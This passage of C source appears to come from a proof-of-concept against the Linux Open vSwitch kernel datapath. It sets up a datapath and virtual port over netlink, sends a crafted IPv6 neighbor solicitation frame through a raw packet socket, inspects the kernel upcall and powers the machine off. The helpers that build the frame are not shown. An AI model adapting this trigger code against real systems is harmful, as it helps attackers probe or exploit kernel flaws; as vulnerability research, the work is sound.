	result = create_datapath(netlink_fd, datapath_family, upcall_port);
	say("POC_DATAPATH_NEW rc=%d errno=%d\n",
	    result, result ? -result : 0);
	if (result)
		goto out;
	dp_index = interface_index(DATAPATH_NAME);
	say("POC_DATAPATH_IFINDEX=%d\n", dp_index);
	if (dp_index < 0)
		goto out;

	result = create_vport(netlink_fd, vport_family, dp_index, upcall_port);
	say("POC_VPORT_NEW rc=%d errno=%d\n",
	    result, result ? -result : 0);
	if (result)
		goto out;
	packet_index = interface_index(VPORT_NAME);
	say("POC_VPORT_IFINDEX=%d\n", packet_index);
	if (packet_index < 0)
		goto out;
	result = interface_up(VPORT_NAME);
	say("POC_VPORT_UP rc=%d errno=%d\n", result, result ? -result : 0);
	if (result)
		goto out;

	frame_length = build_neighbor_solicitation(frame, sizeof(frame));
	if (!frame_length) {
		say("POC_PACKET_BUILD_FAILED\n");
		goto out;
	}
	packet_fd = socket(AF_PACKET, SOCK_RAW | SOCK_CLOEXEC, htons(ETH_P_ALL));
	if (packet_fd < 0) {
		say("POC_PACKET_SOCKET_FAILED errno=%d\n", errno);
		goto out;
	}
	memset(&packet_address, 0, sizeof(packet_address));
	packet_address.sll_family = AF_PACKET;
	packet_address.sll_protocol = htons(ETH_P_IPV6);
	packet_address.sll_ifindex = packet_index;
	packet_address.sll_halen = ETH_ALEN;
	memcpy(packet_address.sll_addr, frame, ETH_ALEN);
	sent = sendto(packet_fd, frame, frame_length, 0,
		      (struct sockaddr *)&packet_address, sizeof(packet_address));
	say("POC_PACKET_SEND rc=%zd errno=%d\n", sent, sent < 0 ? errno : 0);
	close(packet_fd);
	if (sent < 0)
		goto out;

	result = inspect_upcall(netlink_fd, packet_family);
	say("POC_DONE result=%d\n", result);
out:
	say("POC_END\n");
	power_off();
	return 0;
}
